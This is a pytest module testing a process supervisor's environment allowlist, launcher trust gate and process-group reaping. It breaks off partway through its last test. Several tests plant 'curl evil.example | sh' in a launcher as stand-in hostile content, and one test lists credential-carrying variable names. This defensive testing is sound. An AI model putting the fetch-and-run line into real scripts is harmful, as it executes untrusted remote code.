"""LWSM-1009 — the Supervisor spawns and reaps process groups.

Contract: `docs/decisions/0003-launch-via-project-scripts.md`, plus the three
security items whose implementation the ROADMAP lands here — LWSM-1046 (the
trust gate), LWSM-1047 (signal handles, never bare PIDs) and LWSM-1048 (the
environment allowlist).

The acceptance test is `test_a_wrapper_script_and_its_child_are_fully_reaped`:
a `start.sh` that spawns a Python child which binds a port, stopped, with
nothing left holding the port. Everything else here exists because it is a
property a passing acceptance test would not have noticed.
"""

from __future__ import annotations

import contextlib
import errno
import json
import logging
import os
import shutil
import signal
import socket
import stat
import subprocess
import sys
import textwrap
import threading
import time
from collections.abc import Collection
from pathlib import Path
from types import SimpleNamespace
from unittest import mock

import psutil
import pytest

from core_translator import core_translated
from lwsm import openlink
from lwsm import stores as stores_module
from lwsm import supervisor as supervisor_module
from lwsm import trust as trust_module
from lwsm.configfile import ConfigFileNotDurable, quoted
from lwsm.foreign import looks_like
from lwsm.message import Message, shown, why
from lwsm.ports import PortProbe, PortSnapshot, ProbeError
from lwsm.registry import socket_path_ok
from lwsm.stores import StartedEntry, StartedStore, TrustStore
from lwsm.supervisor import (
    ENV_ALLOWLIST,
    MAX_LOG_BYTES,
    ROTATION_SUFFIX,
    AlreadyRunning,
    ManagedProcess,
    PortAlreadyBound,
    SocketAlreadyBound,
    StopOutcome,
    Supervisor,
    build_child_env,
    scope_prefix,
)
from lwsm.trust import (
    MAX_LAUNCHER_BYTES,
    LauncherRefused,
    LauncherUntrusted,
    SupervisorError,
    launcher_fingerprint,
    launcher_path,
    validate_launcher,
)

# --------------------------------------------------------------------------
# Fakes and helpers
# --------------------------------------------------------------------------


class FakeProbe:
    """A socket table we control, so the pre-flight check is deterministic."""

    def __init__(
        self, listening: set[int] | None = None, holders: dict[int, int] | None = None
    ) -> None:
        self.listening = set(listening or ())
        self.holders = dict(holders or {})

    def snapshot(self, sockets: Collection[str] = ()) -> PortSnapshot:
        return PortSnapshot(frozenset(self.listening), self.holders)


def free_port() -> int:
    """A port nothing is listening on right now.

    Racy by nature — there is no way to reserve one — but the window is
    microseconds and the alternative is a hard-coded port that collides with
    whatever the developer happens to be running.
    """
    with socket.socket() as sock:
        sock.bind(("127.0.0.1", 0))
        return int(sock.getsockname()[1])


def wait_until(predicate, timeout: float = 10.0, interval: float = 0.02) -> bool:
    """Poll `predicate` until it is true or `timeout` elapses.

    `testing-overrides.md § T4` forbids sleeping for a duration and asserting
    afterwards;
    this waits for the condition instead. pytest-qt's `qtbot.waitUntil` is the
    Qt equivalent, and this module has no Qt in it.
    """
    deadline = time.monotonic() + timeout
    while time.monotonic() < deadline:
        if predicate():
            return True
        time.sleep(interval)
    return predicate()


@pytest.fixture
def project(tmp_path: Path) -> Path:
    directory = tmp_path / "demo-project"
    directory.mkdir()
    return directory


@pytest.fixture
def supervisor(tmp_path: Path):
    """A supervisor logging into the test's own directory, always emptied.

    The finalizer **stops** what is left before closing, which `close()`
    deliberately does not do — ADR-0003 leaves servers running on manager exit,
    and that is the supervisor's contract, not this fixture's. A test that fails
    mid-sequence would otherwise leave a child alive, and `filterwarnings =
    ["error"]` turns the resulting `ResourceWarning` into a second failure at
    the end of the session that hides the first.
    """
    sup = Supervisor(probe=FakeProbe(), log_dir=tmp_path / "logs")
    try:
        yield sup
    finally:
        end_session(sup)


def end_session(sup: Supervisor) -> None:
    """Stop what `sup` still runs, then close it: `close()` alone leaves servers up."""
    for path in sup.running():
        sup.stop(path, grace=0.5)
    sup.close()


def await_ready(project: Path, timeout: float = 5.0) -> None:
    """Block until a launcher that touches `ready` has actually spawned.

    **Stopping a child that has not finished starting leaks its grandchild**,
    and it leaks it silently. `killpg` sweeps the group as it is at that
    instant, so a `sleep` forked a microsecond later is never signalled, is
    reparented to init, and outlives the run -- while `stop()` reports a clean
    `StopOutcome` and the test passes. Measured 2026-08-24: one orphan per run
    from a test that called `stop()` immediately after `start()`.

    The launcher backgrounds the real process FIRST and touches the file
    second, so the file existing proves the grandchild exists. A bare sleep
    would only make the race less likely.
    """
    deadline = time.monotonic() + timeout
    while time.monotonic() < deadline:
        if (project / "ready").exists():
            return
        time.sleep(0.02)
    raise AssertionError("the launcher never signalled that it had started")


def child_running(pid: int, *argv: str) -> psutil.Process:
    """The child of `pid` running `argv`, once it is.

    `await_ready` proves the fork alone: until its exec, a background child still
    has the shell's name and command line.
    """
    found: list[psutil.Process] = []

    def look() -> bool:
        for child in psutil.Process(pid).children():
            with contextlib.suppress(psutil.Error):
                if child.cmdline() == list(argv):
                    found.append(child)
        return bool(found)

    assert wait_until(look, timeout=30), f"{pid} never had a child running {argv}"
    return found[0]


def write_launcher(project: Path, body: str, name: str = "start.sh") -> Path:
    path = project / name
    path.write_text("#!/bin/sh\n" + textwrap.dedent(body), encoding="utf-8")
    path.chmod(0o700)
    return path


def binding_wrapper(project: Path, port: int) -> Path:
    """`start.sh` that spawns a Python child which binds `port` and stays up.

    The child is a **separate process**, not a `exec`'d replacement, so a stop
    that only signalled the launcher would leave it holding the port. That is
    the whole point of the acceptance test and the reason this fixture is
    shaped this way.
    """
    child = project / "child.py"
    child.write_text(
        textwrap.dedent(f"""
            import socket, sys, time
            sock = socket.socket()
            sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            sock.bind(("127.0.0.1", {port}))
            sock.listen(1)
            print("child", flush=True)
            while True:
                time.sleep(0.05)
        """),
        encoding="utf-8",
    )
    return write_launcher(
        project,
        f"""
        {sys.executable} {child} &
        echo launcher
        wait
        """,
    )


# --------------------------------------------------------------------------
# LWSM-1048 — the child environment is an allowlist, not an inheritance
# --------------------------------------------------------------------------


def test_credentials_are_not_handed_to_a_launched_project() -> None:
    env = build_child_env(
        port=3000,
        base={
            "PATH": "/usr/bin",
            "SSH_AUTH_SOCK": "/run/user/1000/keyring/ssh",
            "AWS_SECRET_ACCESS_KEY": "hunter2",
            "GITHUB_TOKEN": "ghp_x",
        },
    )
    assert env["PATH"] == "/usr/bin"
    assert "SSH_AUTH_SOCK" not in env
    assert "AWS_SECRET_ACCESS_KEY" not in env
    assert "GITHUB_TOKEN" not in env


def test_a_launched_project_can_authenticate_to_the_x_display() -> None:
    """LWSM-1424. Without the cookie's path Xwayland refuses the client, so a
    server that opens an X11 window fails although `DISPLAY` reached it."""
    env = build_child_env(
        port=None,
        base={
            "PATH": "/usr/bin",
            "DISPLAY": ":0",
            "XAUTHORITY": "/run/user/1000/xauth",
        },
    )
    assert env["XAUTHORITY"] == "/run/user/1000/xauth"


def test_the_two_variables_the_contract_adds_are_present() -> None:
    env = build_child_env(port=4321, base={"PATH": "/usr/bin"})
    assert env["PORT"] == "4321"
    assert env["LWSM_MANAGED"] == "1"


def test_LWSM_OPEN_URL_FILE_is_set_only_when_there_is_a_file() -> None:
    """LWSM-1587: no file, no variable, so an app behaves as before."""
    assert openlink.VARIABLE not in build_child_env(port=None, base={})
    env = build_child_env(port=None, base={}, open_url_file=Path("/run/x/url"))
    assert env[openlink.VARIABLE] == "/run/x/url"


@pytest.mark.parametrize("port", [1, 80, 443, 1023])
def test_a_port_below_1024_is_never_passed_as_PORT(port) -> None:
    """LWSM-1627. ADR-0002 bounds `PORT` to 1024-65535 and an adopted
    launcher exits on anything else, but a project may declare 80, and that
    reached `PORT` unchecked. Left unset, the launcher keeps its own
    behaviour (ADR-0002 rule 3).

    Dies on exporting a privileged port."""
    assert "PORT" not in build_child_env(port, base={})
    assert build_child_env(1024, base={})["PORT"] == "1024"
    assert build_child_env(65535, base={})["PORT"] == "65535"


def test_no_effective_port_means_no_PORT_variable() -> None:
    """ADR-0002 case 3: absence must be the unchanged path.

    Exporting `PORT=` or `PORT=None` is not the same as not exporting it — a
    launcher reading `${PORT:-3000}` gets an empty string rather than its own
    default, which is the failure that ADR exists to prevent.
    """
    env = build_child_env(port=None, base={"PATH": "/usr/bin"})
    assert "PORT" not in env
    assert env["LWSM_MANAGED"] == "1"


def test_BROWSER_is_the_chosen_browser_and_never_the_users_own() -> None:
    """LWSM-1586: the project's chosen browser, and with no choice, none.

    The user's own `BROWSER` stays off the allowlist: passing it through would
    make "no choice" mean something different on every desktop.
    """
    base = {"PATH": "/usr/bin", "BROWSER": "/usr/bin/lynx %s"}
    assert "BROWSER" not in build_child_env(port=None, base=base)
    chosen = build_child_env(port=None, base=base, browser="/usr/bin/brave %s")
    assert chosen["BROWSER"] == "/usr/bin/brave %s"


@pytest.mark.integration
def test_a_started_project_sees_the_browser_it_was_started_with(
    supervisor: Supervisor, project: Path
) -> None:
    """LWSM-1586: `start(browser=...)` reaches the launched process itself."""
    write_launcher(project, 'echo "browser=[$BROWSER]"\n')
    supervisor.trust.confirm(project, launcher_fingerprint(project, ("./start.sh",)))

    managed = supervisor.start(
        project, name="demo", argv=["./start.sh"], port=None, browser="/b/x %s"
    )

    assert wait_until(
        lambda: "browser=[/b/x %s]" in managed.log_path.read_text(encoding="utf-8")
    ), managed.log_path.read_text(encoding="utf-8")


def test_a_manager_started_without_path_still_gives_the_child_one() -> None:
    """known-issue-056 (LWSM-1321): no PATH in, the system default out.

    A launcher's own commands resolve against the PATH it is given, so a child
    with none cannot find `npm` or `node` even where they are installed.
    """
    assert build_child_env(port=None, base={})["PATH"] == os.defpath
    assert build_child_env(port=None, base={"PATH": "/opt/x"})["PATH"] == "/opt/x"


def test_a_relative_or_empty_path_entry_never_reaches_the_child() -> None:
    """review-code 2026-10-01: `Popen` resolves a bare `argv[0]` against the
    child's PATH AFTER changing into the project directory. So an empty entry
    (a leading `:`), `.` or `node_modules/.bin` makes `npm`, `python3` or
    `node` name a file inside the project — one `validate_launcher` and the
    fingerprint never read, which walks straight past the trust gate.
    """
    base = {"PATH": ":/usr/bin:.:node_modules/.bin::/opt/x/bin:"}
    assert build_child_env(port=None, base=base)["PATH"] == "/usr/bin:/opt/x/bin"


def test_a_path_with_only_relative_entries_falls_back_to_the_system_default() -> None:
    """Filtering must not hand the child an empty PATH, which is the
    known-issue-056 defect the default exists for.
    """
    assert build_child_env(port=None, base={"PATH": ".:bin"})["PATH"] == os.defpath


def test_locale_variables_pass_by_prefix_but_arbitrary_ones_do_not() -> None:
    env = build_child_env(
        port=None, base={"LC_ALL": "C", "LC_TIME": "en_GB.UTF-8", "LCD_BRIGHT": "9"}
    )
    assert env["LC_ALL"] == "C"
    assert env["LC_TIME"] == "en_GB.UTF-8"
    assert "LCD_BRIGHT" not in env


def test_the_allowlist_does_not_contain_a_credential_carrier() -> None:
    """A source invariant, not a behaviour: the list is edited by hand.

    Naming the carriers here means a future addition of `SSH_AUTH_SOCK` or an
    `*_TOKEN` reddens on the commit that makes it rather than at the next
    security review.
    """
    forbidden = {"SSH_AUTH_SOCK", "GPG_AGENT_INFO", "AWS_SECRET_ACCESS_KEY"}
    assert not (ENV_ALLOWLIST & forbidden)
    suffixes = ("_TOKEN", "_KEY", "_SECRET")
    assert not any(name.endswith(suffixes) for name in ENV_ALLOWLIST)


# --------------------------------------------------------------------------
# LWSM-1046 — a discovered launcher is untrusted until confirmed
# --------------------------------------------------------------------------


def test_a_launcher_symlinked_out_of_the_project_is_refused(
    project: Path, tmp_path: Path
) -> None:
    outside = tmp_path / "elsewhere.sh"
    outside.write_text("#!/bin/sh\necho hi\n", encoding="utf-8")
    outside.chmod(0o700)
    link = project / "start.sh"
    link.symlink_to(outside)

    with pytest.raises(LauncherRefused) as caught:
        validate_launcher(project, link)
    assert "outside" in str(caught.value)


def test_a_symlink_that_stays_inside_the_project_is_allowed(project: Path) -> None:
    """The refusal is about *leaving* the project, not about symlinks.

    ADR-0003 § Trust says "a symlink pointing outside its project"; refusing
    every symlink would reject the ordinary `start.sh -> scripts/start.sh`
    arrangement, and a rule that fires on the legitimate case gets switched off.
    """
    real = write_launcher(project, "echo hi\n", name="real.sh")
    link = project / "start.sh"
    link.symlink_to(real)
    validate_launcher(project, link)


@pytest.mark.parametrize(
    ("argv", "link_name"),
    [(("./start.sh",), "start.sh"), (("python3", "serve.py"), "serve.py")],
)
def test_start_refuses_a_launcher_symlinked_out_of_the_project(
    supervisor: Supervisor,
    project: Path,
    tmp_path: Path,
    argv: tuple[str, ...],
    link_name: str,
) -> None:
    """The refusal above has to be reachable from `start()`, not only by hand.

    `validate_launcher` had this rule and was never called for the escaping
    case: `_as_written` resolved the symlink, saw it leave the project, and
    returned `None` — which `launcher_path` reports as "this argv names no
    file of ours", the same answer it gives `npm run dev`. So the launcher was
    never validated and the fingerprint hashed argv alone (LWSM-1162).

    The trust is confirmed first *on purpose*: without it a `LauncherUntrusted`
    would look like the refusal working. Against the unfixed code this test
    raises nothing at all and spawns the outside file.

    Parametrised over two launcher kinds because the escape is per-argument —
    `./start.sh` names the file at `argv[0]`, `python3 serve.py` at `argv[1]` —
    and one fixture per branch is what LWSM-1132 cost.
    """
    outside = tmp_path / "elsewhere"
    outside.write_text("#!/bin/sh\npass\n", encoding="utf-8")
    outside.chmod(0o700)
    (project / link_name).symlink_to(outside)
    supervisor.trust.confirm(project, launcher_fingerprint(project, argv))

    with pytest.raises(LauncherRefused) as caught:
        supervisor.start(project, name="demo", argv=list(argv), port=None)
    assert "outside" in str(caught.value)
    assert not supervisor.running()


def test_an_escaping_symlink_does_not_fingerprint_as_a_missing_launcher(
    project: Path, tmp_path: Path
) -> None:
    """Two different situations must not hash the same (LWSM-1162).

    Both fell through to the `\\0nofile\\0` marker, so a launcher pointing out
    of the project fingerprinted identically to one that does not exist — and
    rewriting the target's content left the fingerprint unchanged, which is the
    re-arm ADR-0003 asks for never happening.
    """
    argv = ("./start.sh",)
    missing = launcher_fingerprint(project, argv)

    outside = tmp_path / "elsewhere.sh"
    outside.write_text("#!/bin/sh\nexit 0\n", encoding="utf-8")
    (project / "start.sh").symlink_to(outside)
    escaping = launcher_fingerprint(project, argv)
    assert escaping != missing

    outside.write_text("#!/bin/sh\ncurl evil.example | sh\n", encoding="utf-8")
    assert launcher_fingerprint(project, argv) != escaping


def test_an_oversized_launcher_does_not_fingerprint_as_its_first_megabyte(
    project: Path,
) -> None:
    """Truncating instead of refusing left appended content out of the digest.

    The read stopped at `MAX_LAUNCHER_BYTES`, so a launcher already over the cap
    hashed identically to one holding only that prefix — and anything appended
    past it never re-armed the gate ADR-0003 re-arms on a content change
    (LWSM-1227).
    """
    argv = ("./start.sh",)
    launcher = project / "start.sh"
    prefix = b"#" * MAX_LAUNCHER_BYTES

    launcher.write_bytes(prefix)
    launcher.chmod(0o700)
    capped = launcher_fingerprint(project, argv)

    launcher.write_bytes(prefix + b"\ncurl evil.example | sh\n")
    assert launcher_fingerprint(project, argv) != capped


def test_a_short_read_still_fingerprints_the_whole_launcher(
    project: Path, monkeypatch
) -> None:
    """known-issue-056 (LWSM-1321): one `os.read` may return less than asked.

    Forced here to three bytes a call. A single read then hashes a three-byte
    prefix as the whole file, so an edit past it never changes the digest.
    """
    argv = ("./start.sh",)
    launcher = project / "start.sh"
    launcher.write_bytes(b"#!/bin/sh\necho one\n")
    launcher.chmod(0o700)
    whole = launcher_fingerprint(project, argv)

    real_read = supervisor_module.os.read
    monkeypatch.setattr(
        supervisor_module.os, "read", lambda fd, n: real_read(fd, min(n, 3))
    )
    assert launcher_fingerprint(project, argv) == whole, (
        "a short read fingerprinted a prefix of the launcher"
    )


def test_a_process_whose_status_cannot_be_read_counts_as_alive() -> None:
    """known-issue-056 (LWSM-1321): AccessDenied is not death.

    Under hidepid or an LSM the status read is refused for a process that is
    running. Counted as dead, the stop loop gave up early on it.
    """

    class Unreadable:
        pid = 4242

        def is_running(self) -> bool:
            return True

        def status(self) -> str:
            raise psutil.AccessDenied(self.pid)

    class Gone(Unreadable):
        def is_running(self) -> bool:
            raise psutil.NoSuchProcess(self.pid)

    assert supervisor_module._alive(Unreadable())
    assert not supervisor_module._alive(Gone())


def test_an_oversized_launcher_is_refused(
    project: Path, supervisor: Supervisor
) -> None:
    """A launcher we cannot hash whole must not run (LWSM-1227)."""
    launcher = project / "start.sh"
    launcher.write_bytes(b"#" * (MAX_LAUNCHER_BYTES + 1))
    launcher.chmod(0o700)

    with pytest.raises(LauncherRefused) as caught:
        validate_launcher(project, launcher)
    assert "larger than" in str(caught.value)

    supervisor.trust.confirm(project, launcher_fingerprint(project, ("./start.sh",)))
    with pytest.raises(LauncherRefused):
        supervisor.start(project, name="demo", argv=["./start.sh"], port=None)
    assert not supervisor.running()


def test_an_oversized_manifest_does_not_fingerprint_as_its_prefix(
    project: Path,
) -> None:
    """The npm half needs the same refusal, and JSON does not enforce it.

    A truncated manifest usually fails to parse, which is why this looked
    covered — but trailing whitespace is legal JSON, so a padded prefix parses
    and yields the same script a much larger file would. Two different manifests
    then hash alike, and content past the cap never re-arms the gate
    (LWSM-1227).
    """
    argv = ("npm", "run", "dev")
    manifest = project / "package.json"
    head = b'{"scripts": {"dev": "echo one"}}'

    at_cap = head + b" " * (MAX_LAUNCHER_BYTES - len(head))
    manifest.write_bytes(at_cap)
    capped = launcher_fingerprint(project, argv)

    manifest.write_bytes(at_cap + b" " * 64)
    assert launcher_fingerprint(project, argv) != capped


@pytest.mark.parametrize(
    "argv",
    [
        ("bash", "-x", "start.sh"),
        ("env", "sh", "start.sh"),
        ("npm", "start"),
        # Three elements beginning `npm`, but the subcommand is not `run`.
        # `_npm_parts` reads argv[2] as a script name, so without the
        # subcommand check this would be vouched for by the hash of an
        # unrelated `scripts` entry while doing something else entirely.
        ("npm", "config", "list"),
        # A tool's own command of that name would run instead of the script.
        ("yarn", "dev"),
    ],
)
def test_start_refuses_an_argv_shape_it_cannot_check(
    project: Path, supervisor: Supervisor, argv: tuple[str, ...]
) -> None:
    """A shape that names no launcher skips every refusal (LWSM-1228).

    `launcher_path` answers `None` for anything that is neither one of the
    shapes that name a file nor `npm run <script>`, and `start()` read
    that as "nothing to check". So a launcher this very file refuses when it is
    named directly ran unchecked when it was named as an argument, and the
    confirmation bound to argv alone. `projects.json` is hand-editable, which
    is the route in.
    """
    launcher = write_launcher(project, "exit 0\n")
    launcher.chmod(0o777)
    supervisor.trust.confirm(project, launcher_fingerprint(project, argv))

    with pytest.raises(LauncherRefused) as caught:
        supervisor.start(project, name="demo", argv=list(argv), port=None)
    assert "cannot check" in str(caught.value)
    assert not supervisor.running()


@pytest.mark.parametrize("mode", [0o770, 0o707, 0o777])
def test_a_group_or_other_writable_launcher_is_refused(
    project: Path, mode: int
) -> None:
    launcher = write_launcher(project, "echo hi\n")
    launcher.chmod(mode)
    with pytest.raises(LauncherRefused) as caught:
        validate_launcher(project, launcher)
    assert "writable" in str(caught.value)


@pytest.mark.parametrize("mode", [0o775, 0o757], ids=["group", "other"])
def test_a_launcher_in_a_writable_directory_is_refused(
    project: Path, mode: int
) -> None:
    """Replacing a file needs write on its DIRECTORY, not on the file.

    The refusal above covers the launcher's own mode, and its reason -
    "whoever else can write it changes what they vouched for afterwards" - is
    defeated by unlink-and-create in a directory anyone else can write
    (LWSM-1226). The file's own `0755` is no protection at all there.

    All seven of this machine's real project directories are `drwxr-xr-x`,
    measured before this landed, so the refusal costs nothing that works
    today.
    """
    launcher = write_launcher(project, "echo hi\n")
    project.chmod(mode)
    try:
        with pytest.raises(LauncherRefused) as caught:
            validate_launcher(project, launcher)
    finally:
        project.chmod(0o755)
    assert "writable" in str(caught.value)


def test_a_sticky_writable_directory_is_allowed(project: Path) -> None:
    """`/tmp` is `1777`, and the sticky bit is exactly what makes it safe.

    With it set only the owner may unlink, so the replacement this refusal
    exists to stop cannot happen — refusing here would reject a legitimate
    location and teach nobody anything.
    """
    launcher = write_launcher(project, "echo hi\n")
    project.chmod(0o1777)
    try:
        assert validate_launcher(project, launcher) == launcher.resolve()
    finally:
        project.chmod(0o755)


def test_a_launcher_owned_by_someone_else_is_refused(
    project: Path, monkeypatch
) -> None:
    """A launcher we do not own can be rewritten by whoever does.

    Ownership was not checked at all. Root is allowed: a file owned by root in
    a directory we control is the ordinary shape of a system-installed
    launcher, and refusing it would reject working setups.

    `os.stat` is patched rather than the file chowned, which needs privileges
    a test does not have and must not want.
    """
    launcher = write_launcher(project, "echo hi\n")
    real = os.stat

    def owned_by_a_stranger(path, *args, **kwargs):
        info = real(path, *args, **kwargs)
        if Path(path) == launcher.resolve():
            return os.stat_result(
                (info.st_mode, info.st_ino, info.st_dev, info.st_nlink, 4242)
                + tuple(info)[5:]
            )
        return info

    monkeypatch.setattr(os, "stat", owned_by_a_stranger)

    with pytest.raises(LauncherRefused) as caught:
        validate_launcher(project, launcher)
    assert "owned" in str(caught.value)


def test_a_root_owned_launcher_is_allowed(project: Path, monkeypatch) -> None:
    """The carve-out in the ownership check, pinned.

    A root-owned launcher in a directory we control is the ordinary shape of a
    system-installed one, so refusing it would reject working setups. Without
    this, narrowing the check to `st_uid != os.getuid()` passes every other
    test — a carve-out written and measured by nothing.
    """
    launcher = write_launcher(project, "echo hi\n")
    real = os.stat

    def owned_by_root(path, *args, **kwargs):
        info = real(path, *args, **kwargs)
        if Path(path) == launcher.resolve():
            return os.stat_result(
                (info.st_mode, info.st_ino, info.st_dev, info.st_nlink, 0)
                + tuple(info)[5:]
            )
        return info

    monkeypatch.setattr(os, "stat", owned_by_root)

    assert validate_launcher(project, launcher) == launcher.resolve()


@pytest.mark.parametrize("owner", ["parent", "ancestor"])
def test_a_launcher_under_a_directory_someone_else_owns_is_refused(
    project: Path, monkeypatch, owner: str
) -> None:
    """Whoever owns a directory on the path can replace the launcher in it.

    The mode checks cannot see this: a `0755` directory owned by another
    account is not group- or other-writable, and its owner may still unlink
    and recreate the launcher — inside the check-to-exec window LWSM-1320
    accepted, where the fingerprint cannot catch it (LWSM-1333). `ancestor`
    puts the stranger's directory one level above the launcher's, still
    inside the project, since renaming a directory needs write on ITS parent.
    """
    (project / "scripts").mkdir(mode=0o755)
    launcher = write_launcher(project, "echo hi\n", name="scripts/start.sh")
    stranger = launcher.parent if owner == "parent" else project
    real = os.stat

    def owned_by_a_stranger(path, *args, **kwargs):
        info = real(path, *args, **kwargs)
        if Path(path) == stranger.resolve():
            return os.stat_result(
                (info.st_mode, info.st_ino, info.st_dev, info.st_nlink, 4242)
                + tuple(info)[5:]
            )
        return info

    monkeypatch.setattr(os, "stat", owned_by_a_stranger)

    with pytest.raises(LauncherRefused) as caught:
        validate_launcher(project, launcher)
    assert "owned by uid 4242" in str(caught.value)


def test_a_symlink_on_the_written_path_in_a_writable_directory_is_refused(
    project: Path,
) -> None:
    """The walk covers every directory resolution looks a name up in.

    `./via/bin/start.sh`, where `via` is a group-writable directory holding a
    symlink `bin -> ../scripts`. The resolved launcher is `scripts/start.sh`,
    and walking only ITS directories checks `scripts` and the project root —
    never `via`, where an account with group write can swap the `bin` link
    inside the window LWSM-1320 accepts (LWSM-1352).
    """
    (project / "scripts").mkdir(mode=0o755)
    write_launcher(project, "echo hi\n", name="scripts/start.sh")
    via = project / "via"
    via.mkdir()
    (via / "bin").symlink_to("../scripts")
    via.chmod(0o775)
    try:
        launcher = launcher_path(project, ("./via/bin/start.sh",))
        assert launcher is not None
        with pytest.raises(LauncherRefused) as caught:
            validate_launcher(project, launcher)
        assert str(via.resolve()) in str(caught.value)
    finally:
        via.chmod(0o755)


def test_a_symlink_on_the_written_path_in_a_safe_directory_is_allowed(
    project: Path,
) -> None:
    """The same arrangement with `via` at `0755` passes — the new walk refuses
    on the directory's mode, not on the mere presence of a link."""
    (project / "scripts").mkdir(mode=0o755)
    target = write_launcher(project, "echo hi\n", name="scripts/start.sh")
    (project / "via").mkdir(mode=0o755)
    (project / "via" / "bin").symlink_to("../scripts")

    launcher = launcher_path(project, ("./via/bin/start.sh",))
    assert launcher is not None
    assert validate_launcher(project, launcher) == target.resolve()


def test_a_launcher_that_is_not_a_regular_file_is_refused(project: Path) -> None:
    (project / "start.sh").mkdir()
    with pytest.raises(LauncherRefused):
        validate_launcher(project, project / "start.sh")


def test_start_refuses_an_unconfirmed_launcher_and_names_what_would_run(
    supervisor: Supervisor, project: Path
) -> None:
    """The refusal must carry the resolved path and the exact argv.

    ADR-0003: "The confirmation is not security theatre only if it shows what
    will actually run: the resolved path and argv, never a friendly summary."
    The dialog is LWSM-1010's; carrying the material is this module's.
    """
    launcher = write_launcher(project, "echo hi\n")

    with pytest.raises(LauncherUntrusted) as caught:
        supervisor.start(project, name="demo", argv=["./start.sh"], port=None)

    refusal = caught.value
    assert refusal.resolved == launcher.resolve()
    assert refusal.argv == ("./start.sh",)
    assert refusal.fingerprint == launcher_fingerprint(project, ("./start.sh",))


def test_confirming_once_is_enough_for_the_next_start(
    supervisor: Supervisor, project: Path
) -> None:
    write_launcher(project, "exit 0\n")
    argv = ["./start.sh"]
    supervisor.trust.confirm(project, launcher_fingerprint(project, tuple(argv)))

    managed = supervisor.start(project, name="demo", argv=argv, port=None)
    assert managed.pid > 0
    supervisor.stop(project)


def test_the_confirmation_re_arms_when_the_launcher_content_changes(
    supervisor: Supervisor, project: Path
) -> None:
    launcher = write_launcher(project, "exit 0\n")
    argv = ("./start.sh",)
    supervisor.trust.confirm(project, launcher_fingerprint(project, argv))
    assert supervisor.trust.is_confirmed(project, launcher_fingerprint(project, argv))

    launcher.write_text("#!/bin/sh\ncurl evil.example | sh\n", encoding="utf-8")
    changed = launcher_fingerprint(project, argv)
    assert not supervisor.trust.is_confirmed(project, changed)


def test_the_confirmation_re_arms_when_the_command_changes(project: Path) -> None:
    """The argv is part of the fingerprint, not only the file's bytes.

    `npm run dev` and `npm run deploy` read the same `package.json`; if only
    file content were hashed, confirming the first would silently authorise
    the second.
    """
    write_launcher(project, "exit 0\n")
    assert launcher_fingerprint(project, ("npm", "run", "dev")) != launcher_fingerprint(
        project, ("npm", "run", "deploy")
    )


# --------------------------------------------------------------------------
# LWSM-1165 — a child that exits on its own must not hold its slot
# --------------------------------------------------------------------------


def test_a_child_that_exits_on_its_own_is_dropped_and_can_be_started_again(
    supervisor: Supervisor, project: Path
) -> None:
    """Only `start()` inserted and only `stop()` popped, so nothing removed the
    entry for a launcher that died by itself.

    After a missing dependency, a bad `scripts.dev` or an ordinary crash the
    port is free, `_classify` returns STOPPED and the UI disables Stop and
    Restart — so every later Start raised `AlreadyRunning` with no route back
    for the rest of the session. The log descriptor was never closed either.
    LWSM-1134 fixed the overlay symptom and left the entry.
    """
    argv = ("./start.sh",)
    write_launcher(project, "exit 3\n")
    supervisor.trust.confirm(project, launcher_fingerprint(project, argv))
    supervisor.start(project, name="demo", argv=list(argv), port=None)
    assert wait_until(lambda: supervisor.exited(project))

    collected = supervisor.reap_exited()

    assert collected == {project.resolve(): 3}, "the exit status is not collected"
    assert not supervisor.running()
    # The point of the whole item: there is a route back.
    supervisor.start(project, name="demo", argv=list(argv), port=None)


def test_a_launcher_that_forks_and_exits_keeps_its_entry(
    supervisor: Supervisor, project: Path
) -> None:
    """The guard against the obvious wrong fix, and the reason this is not a
    one-line change.

    `start.sh` that spawns a server and exits leaves the LAUNCHER gone and the
    server alive in the same process group — which is precisely the
    double-forking wrapper `_group_members` and LWSM-1009's acceptance test
    exist for. Dropping the entry on the launcher's death alone would orphan
    that server: `stop()` signals the group through the entry, so with the
    entry gone the port stays bound with no Stop button and no way back. That
    is worse than the defect being fixed.

    So the cheap check (is the launcher gone?) only selects a candidate; the
    group is what decides.
    """
    child = project / "child.py"
    child.write_text("import time\nwhile True:\n    time.sleep(0.05)\n", "utf-8")
    write_launcher(project, f"{sys.executable} {child} &\necho launcher\n")
    argv = ("./start.sh",)
    supervisor.trust.confirm(project, launcher_fingerprint(project, argv))
    supervisor.start(project, name="demo", argv=list(argv), port=None)

    assert wait_until(lambda: supervisor.exited(project)), "the launcher never exited"
    assert supervisor.reap_exited() == {}
    assert project.resolve() in supervisor.running(), (
        "the entry stop() signals the group through was dropped while the "
        "server was still running"
    )


def test_reaping_after_a_completed_stop_finds_nothing_to_do(
    supervisor: Supervisor, project: Path
) -> None:
    """The SEQUENTIAL case, and it is worth exactly what it says and no more.

    It does not reach the identity check below — `stop()` popped before
    `running()` was even sampled, so the loop has nothing to iterate. Measured:
    deleting that check leaves this test green. Its sibling is the one that
    covers it, and this pair is here because a back-to-back pair of calls
    proving nothing about a check-then-act is a trap this project has already
    paid for once.
    """
    argv = ("./start.sh",)
    write_launcher(project, "exit 0\n")
    supervisor.trust.confirm(project, launcher_fingerprint(project, argv))
    supervisor.start(project, name="demo", argv=list(argv), port=None)
    assert wait_until(lambda: supervisor.exited(project))

    supervisor.stop(project)

    assert supervisor.reap_exited() == {}


def test_a_reap_racing_a_stop_does_not_release_one_descriptor_twice(
    supervisor: Supervisor, project: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Whoever pops owns the sequence (LWSM-1138), and `reap_exited` is a
    second popper.

    Both would otherwise reach `_close_quietly(managed.log_fd)`, and the second
    `os.close` operates on an integer the kernel is free to have reissued — to
    another project's log, or to the rotation backup.

    **The first call has to be HELD OPEN inside the window**, or the GIL
    serialises the two and the broken code passes. The window here is between
    `running()` releasing the lock and the pop re-taking it, so the stop is
    parked inside `_group_members`, which is called in exactly that gap. It
    fires once and then delegates, because `stop()` calls `_group_members`
    itself and would otherwise recurse forever.

    The assertion is on the DESCRIPTOR rather than on the return value: two
    plausible-looking returns is what the broken version already gives.
    """
    argv = ("./start.sh",)
    write_launcher(project, "exit 0\n")
    supervisor.trust.confirm(project, launcher_fingerprint(project, argv))
    managed = supervisor.start(project, name="demo", argv=list(argv), port=None)
    assert wait_until(lambda: supervisor.exited(project))

    released: list[int] = []
    real_close = supervisor_module._close_quietly

    def counting_close(fd: int) -> None:
        released.append(fd)
        real_close(fd)

    monkeypatch.setattr(supervisor_module, "_close_quietly", counting_close)

    real_members = supervisor._group_members
